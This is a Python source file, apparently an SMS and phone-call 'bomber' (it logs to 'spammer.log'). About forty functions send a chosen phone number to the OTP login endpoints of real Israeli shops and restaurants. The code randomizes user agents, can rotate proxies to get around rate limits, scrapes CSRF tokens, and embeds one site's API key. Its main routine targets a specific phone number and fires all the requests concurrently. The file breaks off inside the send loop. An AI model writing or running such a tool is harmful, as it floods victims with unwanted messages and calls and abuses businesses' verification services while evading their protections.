import concurrent.futures
import requests
import logging
import random
import uuid
from urllib.parse import urlparse
from bs4 import BeautifulSoup

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    handlers=[
        logging.FileHandler("spammer.log", encoding="utf-8")
    ]
)


def generate_user_agent():
    browsers = [
        ("Chrome", random.choice(["70", "75", "80", "85", "90", "95"])),
        ("Firefox", random.choice(["60", "65", "70", "75", "80", "85"])),
        ("Safari", random.choice(["11", "12", "13", "14", "15"])),
        ("Edge", random.choice(["80", "85", "90", "95"])),
    ]

    os_list = [
        "Windows NT 10.0; Win64; x64",
        "Macintosh; Intel Mac OS X 10_15_7",
        "Linux; Android 10; Pixel 4",
        "Windows NT 6.1; Win64; x64; rv:72.0",
        "X11; Ubuntu; Linux x86_64"
    ]

    browser, version = random.choice(browsers)
    os = random.choice(os_list)

    user_agent = f"Mozilla/5.0 ({os}) AppleWebKit/537.36 (KHTML, like Gecko) {browser}/{version}.0 Safari/537.36"

    logging.info(f"Generated user agent: {user_agent}")
    return user_agent


def load_proxies(filename="proxies.txt"):
    proxies = []
    with open(filename, "r") as file:
        for line in file.readlines():
            line = line.strip()
            proxies.append(line)
    logging.info(f"Loaded proxies: {proxies}")
    return proxies


def get_random_proxy(proxies_list):
    random_proxy = random.choice(proxies_list)
    logging.info(f"Got random proxy: {random_proxy}")
    return random_proxy


def parse_proxy(proxy_str):
    try:
        parsed = urlparse(proxy_str)

        if "@" in parsed.netloc:
            user_info = parsed.netloc.split("@")[0]
            ip_port = parsed.netloc.split("@")[1]
            username, password = user_info.split(":")
            ip, port = ip_port.split(":")

            proxies = {
                "http": f"{parsed.scheme}://{username}:{password}@{ip}:{port}",
                "https": f"{parsed.scheme}://{username}:{password}@{ip}:{port}"
            }
        else:
            ip, port = parsed.netloc.split(":")

            proxies = {
                "http": f"{parsed.scheme}://{ip}:{port}",
                "https": f"{parsed.scheme}://{ip}:{port}"
            }

        logging.info(f"Parsed proxy: {proxies}")
        return proxies

    except Exception as e:
        logging.error(f"Error parsing proxy {proxy_str}: {e}")
        return None


def get_proxies(proxies_list, use_proxies):
    if use_proxies:
        proxy = get_random_proxy(proxies_list)
        return parse_proxy(proxy)
    return None


def send_sms_urbanica(phone_number, proxies=None):
    return requests.post(
        "https://www.urbanica-wh.com/customer/ajax/post/",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.urbanica-wh.com",
            "referer": "https://www.urbanica-wh.com/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_castro(phone_number, proxies=None):
    return requests.post(
        "https://www.castro.com/customer/ajax/post/",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.castro.com",
            "referer": "https://www.castro.com/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_golfkids(phone_number, proxies=None):
    return requests.post(
        "https://www.golfkids.co.il/customer/ajax/post/",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.golfkids.co.il",
            "referer": "https://www.golfkids.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_timberland(phone_number, proxies=None):
    return requests.post(
        "https://www.timberland.co.il/customer/ajax/post/",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.timberland.co.il",
            "referer": "https://www.timberland.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_candid(phone_number, proxies=None):
    return requests.post(
        "https://www.candid.co.il/otp-req",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.candid.co.il",
            "referer": "https://www.candid.co.il/login",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "action": "phone-submit",
            "user_login": "1",
            "redirect": "/",
            "v": phone_number
        },
        proxies=proxies
    )


def send_sms_nine_west(phone_number, proxies=None):
    return requests.post(
        "https://www.nine-west.co.il/customer/ajax/post/",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "connection": "keep-alive",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "host": "www.nine-west.co.il",
            "origin": "https://www.nine-west.co.il",
            "referer": "https://www.nine-west.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_gali(phone_number, proxies=None):
    return requests.post(
        "https://www.gali.co.il/customer/ajax/post/",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "connection": "keep-alive",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "host": "www.gali.co.il",
            "origin": "https://www.gali.co.il",
            "referer": "https://www.gali.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_ronenchen(phone_number, proxies=None):
    return requests.post(
        "https://www.ronenchen.co.il/wp-admin/admin-ajax.php",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.ronenchen.co.il",
            "referer": "https://www.ronenchen.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "action": "datalogics_login_sms",
            "phone": phone_number
        },
        proxies=proxies
    )


def send_sms_hamal(phone_number, proxies=None):
    return requests.post(
        "https://users-auth.hamal.co.il/auth/send-auth-code",
        headers={
            "accept": "application/json, text/plain, */*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/json",
            "origin": "https://hamal.co.il",
            "referer": "https://hamal.co.il/",
            "User-Agent": generate_user_agent(),
        },
        json={
            "value": phone_number,
            "type": "phone",
            "projectId": "1"
        },
        proxies=proxies
    )


def send_sms_myofer(phone_number, proxies=None):
    return requests.post(
        "https://server.myofer.co.il/api/sendAuthSms",
        headers={
            "accept": "application/json, text/plain, */*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "appplatform": "website",
            "content-type": "application/json",
            "origin": "https://myofer.co.il",
            "referer": "https://myofer.co.il/",
            "User-Agent": generate_user_agent(),
        },
        json={
            "phoneNumber": phone_number
        },
        proxies=proxies
    )


def send_sms_papajohns(phone_number, proxies=None):
    return requests.post(
        "https://www.papajohns.co.il/_a/aff_otp_auth",
        headers={
            "accept": "*/*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.papajohns.co.il",
            "referer": "https://www.papajohns.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "phone": phone_number
        },
        proxies=proxies
    )


def send_sms_burgeranch(phone_number, proxies=None):
    return requests.post(
        "https://app.burgeranch.co.il/_a/aff_otp_auth",
        headers={
            "accept": "*/*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://app.burgeranch.co.il",
            "referer": "https://app.burgeranch.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "phone": phone_number
        },
        proxies=proxies
    )


def send_sms_globes(phone_number, proxies=None):
    return requests.post(
        "https://www.globes.co.il/news/login-2022/ajax_handler.ashx?get-value-type",
        headers={
            "accept": "text/plain, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "referer": "https://www.globes.co.il/",
            "origin": "https://www.globes.co.il",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "value": phone_number,
            "value_type": None
        },
        proxies=proxies
    )


def send_sms_bfresh(phone_number, proxies=None):
    return requests.post(
        "https://b-fresh.org.il/_a/aff_otp_auth",
        headers={
            "accept": "*/*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "referer": "https://b-fresh.org.il/",
            "origin": "https://b-fresh.org.il",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "phone": phone_number
        },
        proxies=proxies
    )


def send_sms_pizzahut(phone_number, proxies=None):
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    return requests.post(
        "https://api-ns.atmos.co.il/rest/1/auth/sendValidationCode",
        headers={
            "Accept": "application/json, text/plain, */*",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Origin": "https://order.pizzahut.co.il",
            "Referer": "https://order.pizzahut.co.il/",
            "User-Agent": generate_user_agent(),
        },
        data=(
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n"
            f"1\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"phone\"\r\n\r\n"
            f"{phone_number}\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"testing\"\r\n\r\n"
            f"false\r\n"
            f"--{boundary}--\r\n"
        ),
        proxies=proxies
    )


def send_sms_japanjapan(phone_number, proxies=None):
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    return requests.post(
        "https://api-ns.atmos.co.il/tenant/il-atmos/auth/sendValidationCode",
        headers={
            "accept": "application/json, text/plain, */*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": f"multipart/form-data; boundary={boundary}",
            "origin": "https://order.atmos.rest",
            "referer": "https://order.atmos.rest/",
            "user-agent": generate_user_agent(),
        },
        data=(
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n"
            f"2\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"phone\"\r\n\r\n"
            f"{phone_number}\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"testing\"\r\n\r\n"
            f"false\r\n"
            f"--{boundary}--\r\n"
        ),
        proxies=proxies
    )


def send_sms_bethaful(phone_number, proxies=None):
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    return requests.post(
        "https://api-ns.atmos.co.il/tenant/il-atmos/auth/sendValidationCode",
        headers={
            "accept": "application/json, text/plain, */*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": f"multipart/form-data; boundary={boundary}",
            "origin": "https://order.atmos.rest",
            "referer": "https://order.atmos.rest/",
            "user-agent": generate_user_agent(),
        },
        data=(
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n"
            f"36\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"phone\"\r\n\r\n"
            f"{phone_number}\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"testing\"\r\n\r\n"
            f"false\r\n"
            f"--{boundary}--\r\n"
        ),
        proxies=proxies
    )


def send_sms_furmans(phone_number, proxies=None):
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    return requests.post(
        "https://api-ns.atmos.co.il/tenant/il-atmos/auth/sendValidationCode",
        headers={
            "accept": "application/json, text/plain, */*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": f"multipart/form-data; boundary={boundary}",
            "origin": "https://order.atmos.rest",
            "referer": "https://order.atmos.rest/",
            "user-agent": generate_user_agent(),
        },
        data=(
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n"
            f"13\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"phone\"\r\n\r\n"
            f"{phone_number}\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"testing\"\r\n\r\n"
            f"false\r\n"
            f"--{boundary}--\r\n"
        ),
        proxies=proxies
    )


def send_sms_steimatzky(phone_number, proxies=None):
    return requests.post(
        "https://www.steimatzky.co.il/customer/ajax/post/",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.steimatzky.co.il",
            "referer": "https://www.steimatzky.co.il/",
            "user-agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest",
        },
        data={
            "bot_validation": "1",
            "type": "login",
            "country_code": "972",
            "telephone": phone_number,
            "code": "",
            "compare_email": "",
            "compare_identity": ""
        },
        proxies=proxies
    )


def send_sms_burgerking(phone_number, proxies=None):
    return requests.post(
        "https://www.burgerking.co.il/_a/aff_otp_auth",
        headers={
            "accept": "*/*",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.burgerking.co.il",
            "referer": "https://www.burgerking.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "phone": phone_number
        },
        proxies=proxies
    )


def send_sms_alonzo(phone_number, proxies=None):
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    return requests.post(
        "https://api-ns.atmos.co.il/rest/2059/auth/sendValidationCode",
        headers={
            "Accept": "application/json, text/plain, */*",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Origin": "https://order.atmos.rest",
            "Referer": "https://order.atmos.rest/",
            "User-Agent": generate_user_agent(),
        },
        data=(
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n"
            f"2059\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"phone\"\r\n\r\n"
            f"{phone_number}\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"testing\"\r\n\r\n"
            f"false\r\n"
            f"--{boundary}--\r\n"
        ),
        proxies=proxies
    )


def send_sms_stepin(phone_number, proxies=None):
    return requests.post(
        "https://www.stepin.co.il/customer/ajax/post/",
        headers={
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://www.stepin.co.il",
            "Referer": "https://www.stepin.co.il/",
            "User-Agent": generate_user_agent(),
            "X-Requested-With": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_aldoshoes(phone_number, proxies=None):
    return requests.post(
        "https://www.aldoshoes.co.il/customer/ajax/post/",
        headers={
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://www.aldoshoes.co.il",
            "Referer": "https://www.aldoshoes.co.il/",
            "User-Agent": generate_user_agent(),
            "X-Requested-With": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_hoodies(phone_number, proxies=None):
    return requests.post(
        "https://www.hoodies.co.il/customer/ajax/post/",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.hoodies.co.il",
            "referer": "https://www.hoodies.co.il/",
            "User-Agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_storyonline(phone_number, proxies=None):
    return requests.post(
        "https://story.magicetl.com/public/shopify/apps/otp-login/step-one",
        headers={
            "Content-Type": "application/json",
            "Origin": "https://storyonline.co.il",
            "Referer": "https://storyonline.co.il/",
            "User-Agent": generate_user_agent()
        },
        json={
            "phone": phone_number,
        },
        proxies=proxies
    )


def send_sms_fix(phone_number, proxies=None):
    return requests.post(
        "https://www.fixfixfixfix.co.il/customer/ajax/post/",
        headers={
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Origin": "https://www.fixfixfixfix.co.il",
            "Referer": "https://www.fixfixfixfix.co.il/",
            "User-Agent": generate_user_agent(),
            "X-Requested-With": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_intima(phone_number, proxies=None):
    return requests.post(
        "https://www.intima-il.co.il/customer/ajax/post/",
        headers={
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Origin": "https://www.intima-il.co.il",
            "Referer": "https://www.intima-il.co.il/",
            "User-Agent": generate_user_agent(),
            "X-Requested-With": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_jackkuba(phone_number, proxies=None):
    return requests.post(
        "https://jack-kuba.co.il/customer/sms/check/",
        headers={
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Accept": "*/*",
            "Origin": "https://jack-kuba.co.il",
            "Referer": "https://jack-kuba.co.il/",
            "User-Agent": generate_user_agent(),
            "X-Requested-With": "XMLHttpRequest"
        },
        data={
            "telephone": phone_number,
        },
        proxies=proxies
    )


def send_sms_speedo(phone_number, proxies=None):
    return requests.post(
        "https://speedo.co.il/wp-admin/admin-ajax.php",
        headers={
            "User-Agent": generate_user_agent(),
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With": "XMLHttpRequest",
            "Referer": "https://speedo.co.il/",
            "Origin": "https://speedo.co.il"
        },
        data={
            "mobile_number": phone_number,
            "OtpType": "sms",
            "action": "send_otp"
        },
        proxies=proxies
    )


def send_sms_chitadelivery(phone_number, proxies=None):
    return requests.post(
        "https://chitadelivery-cx.com/usersapi/Authentication/SendOtpPinCode",
        headers={
            "User-Agent": generate_user_agent(),
            "Accept": "application/json",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Content-Type": "application/json",
            "Origin": "https://chitadelivery-cx.com",
            "Referer": "https://chitadelivery-cx.com/login"
        },
        json={
            "phoneNumber": phone_number
        },
        proxies=proxies
    )


def send_sms_victoriassecret(phone_number, proxies=None):
    return requests.post(
        "https://www.victoriassecret.co.il/customer/ajax/post/",
        headers={
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://www.victoriassecret.co.il",
            "Referer": "https://www.victoriassecret.co.il/",
            "User-Agent": generate_user_agent(),
            "X-Requested-With": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_delta(phone_number, proxies=None):
    return requests.post(
        "https://www.delta.co.il/customer/ajax/post/",
        headers={
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://www.delta.co.il",
            "Referer": "https://www.delta.co.il/",
            "User-Agent": generate_user_agent(),
            "X-Requested-With": "XMLHttpRequest"
        },
        data={
            "bot_validation": 1,
            "type": "login",
            "telephone": phone_number,
            "code": None,
            "compare_email": None,
            "compare_identity": None
        },
        proxies=proxies
    )


def send_sms_gomobile(phone_number, proxies=None):
    return requests.post(
        "https://api.gomobile.co.il/api/login",
        headers={
            "Accept": "application/json",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.5",
            "Content-Type": "application/json",
            "Origin": "https://www.gomobile.co.il",
            "Referer": "https://www.gomobile.co.il/",
            "User-Agent": generate_user_agent()
        },
        json={
            "phone": phone_number
        },
        proxies=proxies
    )


def send_sms_olsale(phone_number, proxies=None):
    return requests.post(
        "https://www.olsale.co.il/login/by-sms",
        headers={
            "Accept": "application/json, text/plain, */*",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/json",
            "Origin": "https://www.olsale.co.il",
            "Referer": "https://www.olsale.co.il/",
            "User-Agent": generate_user_agent()
        },
        json={
            "id": "",
            "phonenumber": phone_number,
            "digits": "",
            "status": "send-code"
        },
        proxies=proxies
    )


def send_sms_prego(phone_number, proxies=None):
    return requests.post(
        "https://www.prego.co.il/_a/aff_otp_auth",
        headers={
            "accept": "*/*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.prego.co.il",
            "referer": "https://www.prego.co.il/",
            "user-agent": generate_user_agent(),
            "x-requested-with": "XMLHttpRequest"
        },
        data={
            "phone": phone_number
        },
        proxies=proxies
    )


def send_sms_mobile_rami_levy(phone_number, proxies=None):
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    return requests.post(
        "https://mobile.rami-levy.co.il/api/Helpers/OTP",
        headers={
            "accept": "*/*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": f"multipart/form-data; boundary={boundary}",
            "origin": "https://mobile.rami-levy.co.il",
            "priority": "u=1, i",
            "referer": "https://mobile.rami-levy.co.il/Home/Login",
            "user-agent": generate_user_agent()
        },
        data=(
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"phone\"\r\n\r\n"
            f"{phone_number}\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"template\"\r\n\r\n"
            f"OTP\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"act1\"\r\n\r\n"
            f"1\r\n"
            f"--{boundary}--\r\n"
        ),
        proxies=proxies
    )


def send_call_mobile_rami_levy(phone_number, proxies=None):
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    return requests.post(
        "https://mobile.rami-levy.co.il/api/Helpers/OTP",
        headers={
            "accept": "*/*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": f"multipart/form-data; boundary={boundary}",
            "origin": "https://mobile.rami-levy.co.il",
            "priority": "u=1, i",
            "referer": "https://mobile.rami-levy.co.il/Home/Login",
            "user-agent": generate_user_agent()
        },
        data=(
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"phone\"\r\n\r\n"
            f"{phone_number}\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"template\"\r\n\r\n"
            f"OTP\r\n"
            f"--{boundary}\r\n"
            f"Content-Disposition: form-data; name=\"act1\"\r\n\r\n"
            f"2\r\n"
            f"--{boundary}--\r\n"
        ),
        proxies=proxies
    )


def send_sms_mishloha(phone_number, proxies=None):
    mishloha_api_key = "BA6A19D2-F5BD-4B75-A080-6BD1E2FBEF54"
    return requests.post(
        f"https://webapi.mishloha.co.il/api/profile/sendSmsVerificationCodeByPhoneNumber?apiKey={mishloha_api_key}",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/json",
            "origin": "https://www.mishloha.co.il",
            "priority": "u=1, i",
            "referer": "https://www.mishloha.co.il/",
            "user-agent": generate_user_agent()
        },
        json={
            "phoneNumber": phone_number,
        },
        proxies=proxies
    )


def send_call_mishloha(phone_number, proxies=None):
    mishloha_api_key = "BA6A19D2-F5BD-4B75-A080-6BD1E2FBEF54"
    return requests.post(
        f"https://webapi.mishloha.co.il/api/profile/sendSmsVerificationCodeByPhoneNumber?apiKey={mishloha_api_key}",
        headers={
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/json",
            "origin": "https://www.mishloha.co.il",
            "priority": "u=1, i",
            "referer": "https://www.mishloha.co.il/",
            "user-agent": generate_user_agent()
        },
        json={
            "phoneNumber": phone_number,
            "sourceFrom": "AuthJS",
            "isCalling": True
        },
        proxies=proxies
    )


def send_sms_zinger(phone_number, proxies=None):
    session = requests.Session()
    if proxies:
        session.proxies.update(proxies)
    resp = session.get("https://www.zinger-organic.com/frontend/getindexcall")
    soup = BeautifulSoup(resp.text, "html.parser")
    token = soup.find("input", {"name": "_token"}).get("value")
    headers = {
        "accept": "*/*",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "origin": "https://www.zinger-organic.com",
        "priority": "u=1, i",
        "referer": "https://www.zinger-organic.com/",
        "user-agent": generate_user_agent(),
        "x-requested-with": "XMLHttpRequest",
    }
    data = {
        "phone_number": phone_number,
        "_token": token,
        "login_message_type": "sms",
    }
    return session.post("https://www.zinger-organic.com/frontend/getindexcall", headers=headers, data=data)


def send_task(func, phone_number, proxies_list, use_proxies):
    proxies = None
    if use_proxies:
        proxy = get_random_proxy(proxies_list)
        proxies = parse_proxy(proxy)

    response = func(phone_number, proxies)
    status_code = response.status_code
    if 200 <= status_code < 300:
        logging.info(f"{func.__name__} -> SUCCESS -> {response.json()}")
        print(f"{func.__name__} -> SUCCESS")
    else:
        logging.info(f"{func.__name__} -> FAILURE -> {response.json()}")
        print(f"{func.__name__} -> FAILURE")


def main():
    phone_numbers = ["0525894011"]
    send_count = 1
    use_proxies = False

    proxies_list = load_proxies("proxies.txt") if use_proxies else []

    functions = [
        send_sms_urbanica,
        send_sms_castro,
        send_sms_golfkids,
        send_sms_timberland,
        send_sms_candid,
        send_sms_nine_west,
        send_sms_gali,
        send_sms_ronenchen,
        send_sms_hamal,
        send_sms_myofer,
        send_sms_papajohns,
        send_sms_burgeranch,
        send_sms_globes,
        send_sms_bfresh,
        send_sms_pizzahut,
        send_sms_japanjapan,
        send_sms_bethaful,
        send_sms_furmans,
        send_sms_steimatzky,
        send_sms_burgerking,
        send_sms_alonzo,
        send_sms_stepin,
        send_sms_aldoshoes,
        send_sms_hoodies,
        send_sms_storyonline,
        send_sms_fix,
        send_sms_intima,
        send_sms_jackkuba,
        send_sms_speedo,
        send_sms_chitadelivery,
        send_sms_victoriassecret,
        send_sms_delta,
        send_sms_gomobile,
        send_sms_olsale,
        send_sms_prego,
        send_sms_mobile_rami_levy,
        send_call_mobile_rami_levy,
        send_sms_mishloha,
        send_call_mishloha,
        send_sms_zinger
    ]

    with concurrent.futures.ThreadPoolExecutor() as executor:
        futures = []

        for _ in range(send_count):
